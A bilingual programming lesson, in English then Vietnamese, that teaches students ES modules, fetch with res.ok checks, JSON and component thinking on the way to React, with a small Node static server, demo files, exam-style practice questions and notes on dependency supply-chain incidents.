<p><strong>The attacker's corner and real incidents when using other people's code.</strong> In March 2016 a tiny package called <strong>left-pad</strong> (it does one thing: add characters to the start of a string) was removed from npm by its author; many projects depended on it indirectly, so for a short time they could not build until npm restored the package. Lesson: one <code>import</code> line is <strong>one dependency</strong>; the more packages, the more things outside your control. Heavier: in 2024 security researchers (such as the firm Sansec) warned that the domain <strong>polyfill.io</strong> — a CDN service that very many sites embedded with a single script tag — had, after changing owner, started serving malicious code to those sites. Defences: (1) <strong>pin versions</strong> of libraries and install them into your own project instead of embedding script tags from unknown addresses; (2) when you must use a CDN, use the <code>integrity</code> attribute (SRI) if the source supports it; (3) review your dependency list regularly.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — embedding a library through a script tag at an "unpinned" address and forgetting about it.</strong> An address like <code>…/latest/…</code> means today you run this version, next week you may run another (or someone else's). Pin the exact version number, and for serious projects install it with npm so the version is locked in <code>package-lock.json</code>.</p></div>

<h3>How it is done at a company</h3>
<ul>
<li><strong>One responsibility per file.</strong> Typically a separate module for calling the API (for example <code>api.js</code> holding a fetch-JSON helper like <code>taiViec</code> from section 2), one for formatting (dates, money), and the UI lives elsewhere. You change the API address in <strong>one</strong> place.</li>
<li><strong>The API address is not hard-coded</strong> but read from environment configuration (dev/staging/prod), because each environment has its own address.</li>
<li><strong>Code review will check:</strong> do you check <code>res.ok</code>; do you show loading / error / empty states; is there <code>innerHTML</code> with outside data (usually blocked right in review).</li>
<li><strong>Nobody rebuilds React by hand.</strong> The model in section 3 is for you to <em>understand</em>; in real projects you use React (or Vue, Angular… with the same ideas of components + state). If your SWP391 team picks a React front end, you will walk exactly this road.</li>
</ul>

<h3>What the interviewer will ask</h3>
<ul>
<li><strong>"Does <code>fetch</code> throw when the server returns 404?"</strong> — No. The promise rejects only when no response arrives (network failure, blocked). 404/500 is still a response: you must check <code>res.ok</code> or <code>res.status</code>. And <code>res.json()</code> is its own Promise that can reject when the JSON is broken.</li>
<li><strong>"How is a module different from an ordinary script?"</strong> — Its own scope, strict mode by default, deferred like <code>defer</code>, loaded once per address, has <code>import</code>/<code>export</code> and top-level <code>await</code>, must be served over http(s).</li>
<li><strong>"Why do people use React instead of plain DOM?"</strong> — When a UI grows, plain DOM makes you synchronise data and UI by hand: repeated code, easy to drift, and redrawing the whole tree loses state. React lets you describe the UI as a function of data (components + state) and updates only what changed. The price: a build tool and extra rules to learn (props, state, key).</li>
</ul>

<h3>🎯 What the exam asks</h3>
<p>Plainly: <strong>modules, fetch and React are not in the WED201c FLM outline</strong>, so the TE/PE are unlikely to ask about them directly. But the questions below test exactly the foundation ideas (syntax, JSON, safe text insertion) that "syntax, tags, events" style TE questions often touch. These are questions written by us in the same style, not real exam questions.</p>
<ol>
<li><strong>File <code>util.js</code> has <code>export const a = 1;</code> and <code>export default function f() {}</code>. Which import line is correct?</strong> A. <code>import { f, a } from "./util.js"</code> · B. <code>import f, { a } from "./util.js"</code> · C. <code>import a, { f } from "./util.js"</code> · D. <code>import f from { a } "./util.js"</code>. <em>Answer B.</em> A default export is imported without braces (any name), a named export is imported in braces with the exact name. A is wrong because <code>f</code> is the default, C swaps the roles, D is invalid syntax.</li>
<li><strong>File <code>main.js</code> has <code>import { x } from "./x.js"</code> and is loaded with <code>&lt;script src="main.js"&gt;</code>. The console says "Cannot use import statement outside a module". How do you fix it?</strong> A. Rename <code>.js</code> to <code>.html</code> · B. Add <code>defer</code> · C. Change to <code>&lt;script type="module" src="main.js"&gt;</code> · D. Delete the import line. <em>Answer C.</em> <code>defer</code> only postpones the timing, it does not turn an ordinary script into a module (B is wrong and a popular wrong pick).</li>
<li><strong>The code <code>const res = await fetch("/api/ds"); const ds = await res.json(); ve(ds);</code> runs while the server returns 404 with body <code>{"message":"not found"}</code>. What happens?</strong> A. <code>fetch</code> is rejected and jumps into <code>catch</code> · B. <code>res.json()</code> still returns the object <code>{message}</code> with no error, and <code>ve(ds)</code> runs <code>for…of</code> over an object, so it throws <code>TypeError: dsViec is not iterable</code> (a confusing error on another line, not "HTTP 404") · C. The browser retries automatically · D. <code>res.ok</code> is <code>true</code>. <em>Answer B.</em> A 404 is still a valid response (A is wrong), and <code>res.ok</code> is <code>false</code> (D is wrong); with no <code>res.ok</code> check, the error page's data slips into <code>ve</code>. If the 404 body were an array it would be worse: the page draws garbage and nothing reports an error.</li>
<li><strong>Which string is valid JSON?</strong> A. <code>{ten: "An"}</code> · B. <code>{'ten': 'An'}</code> · C. <code>{"ten": "An",}</code> · D. <code>{"ten": "An"}</code>. <em>Answer D.</em> JSON requires keys and strings in double quotes, forbids a trailing comma (C) and single quotes (B).</li>
<li><strong>To show a user-typed comment in <code>&lt;p id="bl"&gt;</code> without letting them inject code, which line do you use?</strong> A. <code>bl.innerHTML = nd</code> · B. <code>bl.textContent = nd</code> · C. <code>bl.outerHTML = nd</code> · D. <code>document.write(nd)</code>. <em>Answer B.</em> The other three all parse the string as HTML.</li>
</ol>
<p><strong>PE shape to prepare for</strong> (a commonly seen shape, no specific exam verified): given an array of objects in JS, build a list on the page, add a filter or "mark done" button. You use exactly the skills of section 3: one function that builds one row + one function that draws the whole list, <code>textContent</code> instead of <code>innerHTML</code>. In the PE just write an ordinary JS file (no module or fetch needed) unless the task requires it.</p>
<div class="callout warn">A classic way to lose marks: writing <code>import</code> in a PE file and opening it by double-click (file://). The page is blank and you suspect your logic. In the exam room, unless required, use an ordinary script.</div>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>Create the folder <code>a5-demo</code> with <code>02-viec.json</code>, <code>02-fetch.html</code>, <code>02-main.js</code> (retype them from the lesson). Open through Live Server (or <code>node serve.mjs</code> if you have Node).</li>
<li>Add a 6th task to the JSON (valid syntax) and reload: the "loaded … tasks" status line must change its number.</li>
<li>Move the <code>taiViec</code> function out of <code>02-main.js</code> into its own file <code>api.js</code> (<code>export async function taiViec</code>), then <code>import { taiViec } from "./api.js"</code> in <code>02-main.js</code>. In DevTools → Network you now see the extra file <code>api.js</code>.</li>
<li>Try three errors: mistype the import path (drop <code>./</code>), change a JSON key to have no quotes, call <code>?ds=khong-co.json</code>. For each, note the console message and say how to fix it.</li>
<li>Challenge: copy <code>04-thanh-phan.js</code> and <code>04-thanh-phan.html</code>, type text in a note box, then tick a different row — confirm the text disappears.</li>
</ol>
<p><strong>Done when:</strong> the page shows "loaded 6 tasks" with six rows; <code>?ds=khong-co.json</code> shows the error "HTTP 404"; the file <code>api.js</code> appears in the Network tab; and you can read aloud the three module error messages above together with their fixes.</p></div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">module</span><span class="v">A JavaScript file with its own scope, exchanging values with other files through import/export.</span></div>
<div class="kv"><span class="k">import / export</span><span class="v">Keywords that take in / give out a value between modules.</span></div>
<div class="kv"><span class="k">fetch</span><span class="v">A function that sends a network request and returns a Promise of a Response.</span></div>
<div class="kv"><span class="k">JSON</span><span class="v">A text format for exchanging data; keys and strings are always in double quotes.</span></div>
<div class="kv"><span class="k">component</span><span class="v">A reusable piece of UI: data in, interface out.</span></div>
<div class="kv"><span class="k">state</span><span class="v">Data that changes over time and decides what the UI shows now.</span></div>
<div class="kv"><span class="k">props</span><span class="v">Data a parent hands to a child component in React; read-only.</span></div>
<div class="kv"><span class="k">XSS</span><span class="v">An attack that makes a page run the attacker's code; defended with textContent / escaping.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>Modules split code into files with their own scope; remember <code>type="module"</code>, <code>./</code>, the <code>.js</code> extension, and open through http, not file://.</li>
<li>A named export is imported with braces, a default export without; an import is a live binding and runs only once.</li>
<li><code>fetch</code> rejects only on network failure; 404/500 still succeed, so always check <code>res.ok</code>, and <code>res.json()</code> can fail on its own.</li>
<li>Every data-loading list needs four states: loading, error, empty, has data.</li>
<li>Text from outside goes into the page with <code>textContent</code>, not <code>innerHTML</code>; React does this for you inside <code>{…}</code>.</li>
<li>Repeated DOM code leads to components (a function: data in, UI out); React adds state and changing only what changed; next come FER202 and the react course.</li>
</ul>
<p>📌 Sources:</p>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/JavaScript/Guide/Modules" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">MDN — JavaScript modules</span><span class="lc-sub">The full guide to import/export, type="module", dynamic import and import maps, with browser support tables.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/API/Fetch_API/Using_Fetch" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">MDN — Using the Fetch API</span><span class="lc-sub">How to use fetch, check res.ok, read JSON and handle errors, explained with examples.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/JSON" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">MDN — JSON</span><span class="lc-sub">JSON.parse, JSON.stringify and the JSON syntax rules.</span></span>
</a>
<a class="link-card" href="https://react.dev/learn/thinking-in-react" target="_blank" rel="noopener">
  <span class="lc-ico">⚛️</span>
  <span class="lc-body"><span class="lc-title">react.dev — Thinking in React</span><span class="lc-sub">Official docs: how to look at a UI and split it into components. Read it after section 4 of this lesson.</span></span>
</a>
<a class="link-card" href="https://www.coursera.org/learn/javascript" target="_blank" rel="noopener">
  <span class="lc-ico">🎓</span>
  <span class="lc-body"><span class="lc-title">Coursera — Interactivity with JavaScript</span><span class="lc-sub">MOOC 3 of the Web Design for Everybody specialization: the foundations (arrays, loops, forms) this lesson builds on.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">WED201c · Nâng cao · Bài A.5 · Từ WED201c sang FER202</span>
<h2>Chia mã thành module, lấy dữ liệu bằng fetch, gom giao diện thành thành phần: ba bước nối trang web WED201c của bạn với React</h2>
<p class="lead">Đến hết chương 3 bạn đã dựng được trang có tương tác bằng JavaScript thuần. Bài này trả lời một câu hỏi rất thực tế: <strong>khi trang lớn lên, mã JavaScript đó vỡ ở đâu, và React sinh ra để vá đúng những chỗ nào?</strong> Học xong, bạn tự tay làm được ba việc bằng JavaScript thuần, trên trình duyệt: (1) tách mã thành nhiều tệp bằng <code>import</code>/<code>export</code> (module = đơn vị mã tách riêng một tệp); (2) lấy danh sách từ một tệp JSON bằng <code>fetch</code> rồi vẽ ra trang, kèm đủ bốn trạng thái đang tải / lỗi / rỗng / có dữ liệu; (3) nhìn một đoạn mã DOM bị chép đi chép lại và biết vì sao người ta gom nó thành "thành phần" (component). Cuối bài bạn đọc được cùng một danh sách viết bằng React và chỉ ra dòng nào ứng với dòng nào.</p>

<h3>Bài này đứng ở đâu trong môn (và vì sao đáng học)</h3>
<p><strong>Phần này ứng với MOOC 3 – Interactivity with JavaScript (Coursera: <em>Interactivity with JavaScript</em>), Module 3–4 (Arrays &amp; looping, Validating form data), buổi 7</strong> ở chỗ nền: dựng danh sách từ mảng dữ liệu, bắt sự kiện, chống chèn mã. Nhưng <strong>module, fetch và React nằm NGOÀI giáo trình WED201c</strong>: đề cương FLM không có chúng, nên đề TE/PE khó hỏi trực tiếp. Bài này là bài <strong>vượt giáo trình</strong>, dành cho bạn muốn bước tiếp sang <strong>FER202</strong> (môn Front-End Web Development with React, học sau WED201c) mà không bị ngợp.</p>
<p>Ba tình huống để thấy vì sao cần:</p>
<ul>
<li><strong>Đồ án nhóm SWP391.</strong> Bốn bạn cùng viết JS. Bạn A viết hàm <code>dinhDangGia</code> trong <code>trang-chu.js</code>, bạn B chép nó sang <code>gio-hang.js</code>, bạn C chép tiếp sang <code>admin.js</code>. Tuần sau thầy đổi "150000" thành "150.000đ": ba chỗ phải sửa, và chắc chắn có một chỗ bị quên. Module là cách để hàm đó chỉ sống ở <strong>một tệp</strong> mà cả ba nơi cùng nhập (import) về dùng.</li>
<li><strong>OJT ở công ty.</strong> Ticket (phiếu việc) ghi: "Trang danh sách đơn hàng lấy dữ liệu từ API, không được hard-code". Bạn sẽ viết <code>fetch</code>, xử lý lỗi, và khi code review người ta sẽ hỏi "sao lại <code>innerHTML</code>?". Hai nửa bài này chính là bộ kỹ năng đó.</li>
<li><strong>Web thật cuongthai.com.</strong> Giao diện của nó chạy bằng Next.js (một framework dựng trên React); mỗi thẻ khoá học, mỗi dòng bài học là một <strong>thành phần</strong> được dùng lại ở nhiều chỗ. Bạn sẽ thấy tư duy đó nảy ra từ chính nỗi đau "chép mã" ở mục 3.</li>
</ul>
<div class="callout ok">Đã học, không lặp lại ở đây: dựng danh sách từ mảng và <code>textContent</code> vs <code>innerHTML</code> (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d3-7-dom-api">bài 3.7</a>), <code>map</code>/<code>filter</code> và mảng object (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d3-6-ham-mang-vong-lap">bài 3.6</a>), sự kiện (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d3-8-su-kien">bài 3.8</a>). Muốn học kỹ hơn từng nửa: phần nền này bạn có thể đọc ở khoá web-foundations — <a href="/courses/web-foundations/learn?lessonSlug=wf-5-4-fetch-apis">bài 5.4 fetch</a>, <a href="/courses/web-foundations/learn?lessonSlug=wf-5-5-es-modules">bài 5.5 ES module</a> (ở đó đi sâu hơn, cả bên Node); bài này đi theo mạch WED201c: trình duyệt, DOM, và cầu nối sang React.</div>

<h3>Bức tranh lớn: từ một trang tĩnh đến một "ứng dụng"</h3>
<p>Hãy nhìn lại quãng đường bạn đã đi và quãng sắp đi. Mỗi bước sinh ra vì bước trước <strong>đau ở một chỗ cụ thể</strong>:</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">HTML + CSS</span><span class="lz-d">Trang tĩnh. Muốn đổi nội dung phải sửa tay từng thẻ.</span></div>
<div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">JavaScript + DOM</span><span class="lz-d">Trang biết phản ứng, dựng danh sách từ mảng (chương 3). Đau: mã dài ra, nằm trong một tệp.</span></div>
<div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Module (mục 1)</span><span class="lz-d">Chia mã thành nhiều tệp, mỗi tệp một việc, nhập lẫn nhau.</span></div>
<div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">fetch (mục 2)</span><span class="lz-d">Dữ liệu không còn viết cứng trong mã mà đến từ nơi khác (tệp JSON, API).</span></div>
<div class="lz-step"><span class="lz-k">Bước 5</span><span class="lz-t">Thành phần (mục 3–4)</span><span class="lz-d">Giao diện lặp lại được gom thành hàm/khối dùng lại. React làm việc này thành "luật chơi" chính thức.</span></div>
</div>
<p>Và đây là chồng tầng của một trang web hiện đại. Điều quan trọng cần nhớ: <strong>React không thay JavaScript</strong>, nó đứng <em>trên</em> những thứ bạn học trong môn này:</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">React (FER202)</span><span class="lz-v">Thành phần, state (trạng thái), tự cập nhật giao diện khi dữ liệu đổi</span></div>
<div class="lz-layer"><span class="lz-k">Công cụ build (ví dụ Vite)</span><span class="lz-v">Gom nhiều tệp, biên dịch JSX thành JavaScript mà trình duyệt hiểu</span></div>
<div class="lz-layer"><span class="lz-k">ES module + fetch + JSON</span><span class="lz-v">Chuẩn có sẵn trong trình duyệt: chia tệp, lấy dữ liệu (bài này)</span></div>
<div class="lz-layer"><span class="lz-k">DOM API + sự kiện</span><span class="lz-v">Chương 3 của môn này</span></div>
<div class="lz-layer"><span class="lz-k">HTML + CSS</span><span class="lz-v">Chương 1–2 và 4 của môn này</span></div>
</div>
<p>Một quy tắc học cho cả bài: <strong>mỗi mục có mã bạn gõ lại, chạy được, và có chỗ bảo bạn mở DevTools xem gì</strong>. Đừng chỉ đọc. Nội dung hiện trên trang trình duyệt thì bài mô tả bằng lời; còn mọi dòng "kết quả" trong khung xám đều là <strong>output thật</strong> đã chạy trên máy tác giả (Node 26 và Chrome), không phải do tưởng tượng.</p>

<h3>Bước 0 — Bật một máy chủ nhỏ (vì module và fetch không chạy khi bấm đúp mở tệp)</h3>
<p>Từ đầu môn bạn quen bấm đúp tệp <code>.html</code> cho trình duyệt mở. Địa chỉ lúc đó bắt đầu bằng <code>file://</code>. Với trang thường thì ổn, nhưng <strong>với module và fetch thì trình duyệt chặn</strong> (lý do an toàn: một trang mở từ ổ đĩa không được tự ý đọc các tệp khác của bạn). Vậy cần địa chỉ <code>http://</code>. Có hai cách, chọn một:</p>
<ul>
<li><strong>Cách A (khuyên dùng):</strong> trong VS Code cài tiện ích <strong>Live Server</strong> (đã nhắc ở <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d1-5-web-chay-the-nao">bài 1.5</a>), bấm chuột phải vào <code>.html</code> → "Open with Live Server".</li>
<li><strong>Cách B:</strong> máy đã cài Node.js (gõ <code>node -v</code> trong terminal; nếu hiện số phiên bản là có). Lưu tệp dưới đây thành <code>serve.mjs</code> cạnh các trang, chạy <code>node serve.mjs</code>. Không cần cài gói nào. Bạn <em>không</em> cần hiểu hết nó; đây chỉ là máy chủ gửi tệp theo đường dẫn. <strong>Máy chưa có Node thì cứ dùng Cách A (Live Server)</strong>, mọi thứ trong bài vẫn làm được, không cần cài thêm gì.</li>
</ul>
<pre><code class="language-javascript"><span class="tok-comment">// serve.mjs — máy chủ tĩnh tí hon, KHÔNG cần cài gói nào</span>
<span class="tok-comment">// Chạy bằng lệnh: node serve.mjs</span>
<span class="tok-comment">// Cổng mặc định là 18701; muốn đổi: node serve.mjs 18702</span>
import http from "node:http";
import fs from "node:fs";
import path from "node:path";
import { fileURLToPath, pathToFileURL } from "node:url";

const GOC = path.dirname(fileURLToPath(import.meta.url)); <span class="tok-comment">// thư mục chứa serve.mjs</span>
const KIEU = {
  ".html": "text/html; charset=utf-8",
  ".js": "text/javascript; charset=utf-8",   <span class="tok-comment">// module PHẢI nhận kiểu JavaScript</span>
  ".mjs": "text/javascript; charset=utf-8",
  ".json": "application/json; charset=utf-8",
  ".css": "text/css; charset=utf-8",
  ".txt": "text/plain; charset=utf-8",
  ".jsx": "text/plain; charset=utf-8",
};

export function batDau(cong, { im = false } = {}) {
  const may = http.createServer((req, res) =&gt; {
    const duong = decodeURIComponent(new URL(req.url, "http://localhost").pathname);
    const tep = path.normalize(path.join(GOC, duong === "/" ? "/index.html" : duong));
    const hopLe = tep.startsWith(GOC + path.sep) &amp;&amp; fs.existsSync(tep) &amp;&amp; fs.statSync(tep).isFile();
    if (!im) console.log(&#96;&#36;{req.method} &#36;{duong} -&gt; &#36;{hopLe ? 200 : 404}&#96;);
    if (!hopLe) { res.writeHead(404, { "Content-Type": "text/plain; charset=utf-8" }); res.end("Không có tệp này"); return; }
    res.writeHead(200, { "Content-Type": KIEU[path.extname(tep)] ?? "application/octet-stream" });
    fs.createReadStream(tep).pipe(res);
  });
  return new Promise((xong) =&gt; may.listen(cong, "127.0.0.1", () =&gt; xong(may)));
}

if (import.meta.url === pathToFileURL(process.argv[1]).href) {
  const cong = Number(process.argv[2] ?? 18701);
  await batDau(cong);
  console.log(&#96;Mở trình duyệt: http://127.0.0.1:&#36;{cong}/  (Ctrl+C để dừng)&#96;);
}</code></pre>
<p>Chạy xong, mỗi lần trình duyệt xin một tệp, terminal in một dòng nhật ký. Dưới đây là nhật ký thật khi mình xin bốn đường dẫn (ba có, một không có), kèm <strong>kiểu nội dung</strong> (Content-Type) máy chủ gửi về. Hãy để ý: tệp <code>.js</code> phải được gửi với kiểu JavaScript, nếu không trình duyệt từ chối chạy nó như module.</p>
<div class="out">GET /01-module.html -&gt; 200
   → 200 text/html; charset=utf-8
GET /01-main.js -&gt; 200
   → 200 text/javascript; charset=utf-8
GET /01-dinh-dang.js -&gt; 200
   → 200 text/javascript; charset=utf-8
GET /khong-co.js -&gt; 404
   → 404 text/plain; charset=utf-8</div>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — mở trang module bằng bấm đúp (file://) rồi tưởng "mã sai".</strong> Trang không chạy, console đỏ chói lỗi CORS, bạn đi tìm lỗi trong mã trong khi mã đúng. Quy tắc: thấy chữ <code>module</code>, <code>import</code> hoặc <code>fetch</code> thì <strong>luôn mở qua http://</strong> (Live Server hoặc <code>node serve.mjs</code>). Ở bài này mọi trang đều mở bằng địa chỉ dạng <code>http://127.0.0.1:18701/01-module.html</code>.</p></div>

<h3>1. ES module: chia mã thành nhiều tệp bằng import/export</h3>
<h4>Vấn đề của thẻ script thường</h4>
<p>Với <code>&lt;script src="a.js"&gt;</code> rồi <code>&lt;script src="b.js"&gt;</code>, hai tệp <strong>dùng chung một phạm vi toàn cục</strong>. Hình dung cả nhóm viết chung lên <strong>một cái bảng trắng</strong>: ai cũng thấy hết, nên hai người đặt cùng tên biến là đè nhau; và thứ tự dán tệp quan trọng (tệp dùng hàm phải đứng sau tệp định nghĩa hàm). <strong>Module</strong> giống như mỗi người một <strong>ngăn bàn riêng</strong>: mọi thứ để trong ngăn là của riêng bạn, chỉ thứ nào bạn chủ động <strong>xuất</strong> (export) ra thì người khác mới <strong>nhập</strong> (import) về dùng được.</p>
<h4>Cú pháp: export và import</h4>
<table>
<thead><tr><th>Việc cần làm</th><th>Phía tệp xuất (export)</th><th>Phía tệp nhập (import)</th></tr></thead>
<tbody>
<tr><td>Xuất <strong>có tên</strong> (nhiều thứ được)</td><td><code>export function dinhDangGia() {}</code> hoặc <code>export const TEN_SITE = "…"</code></td><td><code>import { dinhDangGia, TEN_SITE } from "./01-dinh-dang.js"</code> — dấu ngoặc nhọn, <strong>tên phải khớp</strong></td></tr>
<tr><td>Xuất <strong>mặc định</strong> (mỗi tệp tối đa một)</td><td><code>export default function chao() {}</code></td><td><code>import chao from "./01-dinh-dang.js"</code> — không ngoặc nhọn, <strong>tự đặt tên</strong> tuỳ ý</td></tr>
<tr><td>Đổi tên khi nhập</td><td>—</td><td><code>import { TEN_SITE as tenSite } from "…"</code></td></tr>
<tr><td>Nhập tất cả vào một "không gian tên"</td><td>—</td><td><code>import * as dd from "./01-dinh-dang.js"</code> rồi gọi <code>dd.dinhDangGia(…)</code></td></tr>
</tbody>
</table>
<h4>Chạy thử từng bước — module đầu tiên</h4>
<p>Tạo thư mục <code>a5-demo</code>, trong đó ba tệp sau (gõ lại, đừng chép-dán, để tay nhớ). Tệp thứ nhất là module "bị nhập":</p>
<pre><code class="language-javascript"><span class="tok-comment">// 01-dinh-dang.js — MỘT module: có phạm vi riêng</span>
const donVi = "đ"; <span class="tok-comment">// không rò ra window</span>

export function dinhDangGia(so) { <span class="tok-comment">// export có tên</span>
  return so.toLocaleString("vi-VN") + donVi;
}

export const TEN_SITE = "Nhóm SWP391";

export default function chao(ten) { <span class="tok-comment">// export mặc định (mỗi module tối đa một)</span>
  return &#96;Xin chào &#36;{ten}, đây là &#36;{TEN_SITE}&#96;;
}</code></pre>
<p>Tệp thứ hai nhập từ tệp thứ nhất, ghi ra console và đổ chữ vào trang:</p>
<pre><code class="language-javascript"><span class="tok-comment">// 01-main.js — module chính, nhập từ module kia</span>
import chao, { dinhDangGia, TEN_SITE as tenSite } from "./01-dinh-dang.js"; <span class="tok-comment">// nhớ "./" và đuôi .js</span>

console.log(chao("Cường"));
console.log(dinhDangGia(150000));
console.log("tenSite:", tenSite);
console.log("typeof donVi:", typeof donVi);              <span class="tok-comment">// donVi là riêng của module kia</span>
console.log("this ở cấp cao nhất:", this);               <span class="tok-comment">// module: undefined</span>

document.getElementById("kq").textContent = chao("Cường") + " — " + dinhDangGia(150000);
document.getElementById("nut-ok").addEventListener("click", () =&gt; {
  document.getElementById("kq").textContent = "Bấm xong: " + dinhDangGia(99000);
});</code></pre>
<p>Tệp thứ ba là trang HTML. Chú ý duy nhất một chỗ khác thẻ script bình thường là <code>type="module"</code>. (Mình thêm <code>00-chung.css</code> chỉ để trang đẹp hơn; bạn bỏ dòng <code>link</code> cũng được.)</p>
<pre><code class="language-html">&lt;!DOCTYPE html&gt;
&lt;html lang="vi"&gt;
&lt;head&gt;
  &lt;meta charset="utf-8"&gt;
  &lt;title&gt;A.5 — 01 module&lt;/title&gt;
  &lt;link rel="stylesheet" href="00-chung.css"&gt;
&lt;/head&gt;
&lt;body&gt;
  &lt;h1&gt;01 — import/export&lt;/h1&gt;
  &lt;p id="kq"&gt;(chưa chạy)&lt;/p&gt;
  &lt;button id="nut-ok"&gt;Cách đúng: addEventListener trong module&lt;/button&gt;
  &lt;button id="nut-loi" onclick="chao('Cường')"&gt;Cách sai: onclick trong HTML&lt;/button&gt;

  <span class="tok-comment">&lt;!-- type="module" là điểm khác với script thường --&gt;</span>
  &lt;script type="module" src="01-main.js"&gt;&lt;/script&gt;
&lt;/body&gt;
&lt;/html&gt;</code></pre>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Mở trang qua http</span><span class="lz-d">Live Server hoặc <code>node serve.mjs</code>, rồi vào <code>/01-module.html</code>. Trang hiện dòng chào kèm "150.000đ".</span></div>
<div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Mở DevTools → Console</span><span class="lz-d">F12 (Windows) hoặc Cmd+Option+I (Mac). Thấy năm dòng log; dòng <code>typeof donVi</code> là <code>undefined</code>: biến riêng của module kia không rò ra ngoài.</span></div>
<div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">DevTools → Network → tải lại</span><span class="lz-d">Thấy <strong>hai</strong> tệp <code>.js</code> được tải: <code>01-main.js</code> trước, rồi <code>01-dinh-dang.js</code> do <code>import</code> kéo theo. Cột Initiator của tệp thứ hai thường chỉ về <code>01-main.js</code> (cách hiển thị có thể khác chút giữa các phiên bản Chrome).</span></div>
<div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Bấm hai nút</span><span class="lz-d">Nút "Cách đúng" đổi chữ trong trang. Nút "Cách sai" (dùng <code>onclick</code> trong HTML) làm console báo đỏ: xem bẫy bên dưới.</span></div>
</div>
<p>Dưới đây là những gì Chrome thật đã ghi khi mình mở trang này (mình dùng Chrome không giao diện, điều khiển bằng mã, rồi bấm nút bằng mã). Dòng <code>Failed to load resource … 404</code> <strong>không phải lỗi của bạn</strong>: đó là trình duyệt tự xin biểu tượng tab <code>/favicon.ico</code> mà trang không có.</p>
<div class="out">=== 01-module.html (qua http) ===
console&gt; Xin chào Cường, đây là Nhóm SWP391
console&gt; 150.000đ
console&gt; tenSite: Nhóm SWP391
console&gt; typeof donVi: undefined
console&gt; this ở cấp cao nhất: undefined
console&gt; (trình duyệt) Failed to load resource: the server responded with a status of 404 (Not Found)
console&gt; (lỗi) ReferenceError: chao is not defined
DOM&gt; #kq = Xin chào Cường, đây là Nhóm SWP391 — 150.000đ
DOM&gt; #kq sau khi bấm nút đúng = Bấm xong: 99.000đ
DOM&gt; typeof window.chao = undefined | typeof window.donVi = undefined</div>
<p>Đọc kết quả: <code>this</code> ở cấp cao nhất của module là <code>undefined</code> (ở script thường nó là <code>window</code>), <code>window.chao</code> và <code>window.donVi</code> đều không có: module <strong>không làm bẩn</strong> phạm vi toàn cục. Đó là lợi ích lớn nhất.</p>

<h4>Module khác script thường ở đâu — bảng nhớ</h4>
<table>
<thead><tr><th>Điểm</th><th>Script thường</th><th><code>type="module"</code></th></tr></thead>
<tbody>
<tr><td>Phạm vi</td><td>Chung toàn trang; <code>var</code> và hàm khai báo ở cấp cao nhất thành thuộc tính của <code>window</code></td><td>Riêng từng tệp; không rò ra <code>window</code></td></tr>
<tr><td>Chế độ nghiêm ngặt (strict mode)</td><td>Phải tự bật bằng <code>"use strict"</code></td><td>Luôn bật sẵn</td></tr>
<tr><td>Thời điểm chạy</td><td>Chạy ngay khi gặp thẻ (chặn việc dựng trang) trừ khi có <code>defer</code>/<code>async</code></td><td>Mặc định như <code>defer</code>: tải song song, chạy <strong>sau khi trang được phân tích xong</strong>, theo thứ tự</td></tr>
<tr><td><code>this</code> ở cấp cao nhất</td><td><code>window</code></td><td><code>undefined</code></td></tr>
<tr><td><code>await</code> ở cấp cao nhất</td><td>Không</td><td>Có (như ở <code>02-main.js</code> bên dưới)</td></tr>
<tr><td>Nạp cùng một tệp nhiều lần</td><td>Chạy lại mỗi lần có thẻ</td><td>Mỗi địa chỉ chỉ nạp và chạy <strong>một lần</strong>, dù nhiều nơi nhập</td></tr>
<tr><td>Cần http(s)?</td><td>Không</td><td>Có (trình duyệt tải bằng cơ chế có kiểm tra nguồn gốc)</td></tr>
</tbody>
</table>
<p>Về "chạy sau khi trang phân tích xong": vì thế mã trong module <strong>không cần</strong> đợi <code>DOMContentLoaded</code> (đã học ở <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d3-8-su-kien">bài 3.8</a>) để tìm phần tử; thẻ <code>&lt;p id="kq"&gt;</code> nằm trên hay dưới thẻ script đều tìm thấy.</p>

<h4>Những sự thật của module, chạy thật</h4>
<p>Luật module do chuẩn ECMAScript quy định, nên trình duyệt và Node cùng tuân theo. Để thấy nhanh mà không phải mở trang, mình chạy bằng Node. Hai tệp: <code>06-dem.mjs</code> bị nhập, <code>06-chay.mjs</code> đi nhập. (Đuôi <code>.mjs</code> là cách bảo Node "đây là ES module"; ở trình duyệt thì bạn không cần đuôi này.)</p>
<pre><code class="language-javascript"><span class="tok-comment">// 06-dem.mjs — module "bị nhập"</span>
console.log("  [06-dem] đang chạy lần đầu (và duy nhất)");
export let dem = 0;
export function tang() { dem += 1; }
export default "giá trị mặc định";</code></pre>
<pre><code class="language-javascript"><span class="tok-comment">// 06-chay.mjs — vài sự thật của ES module (cùng quy tắc ở trình duyệt và Node)</span>
console.log("(1) dòng đầu tiên của 06-chay.mjs");
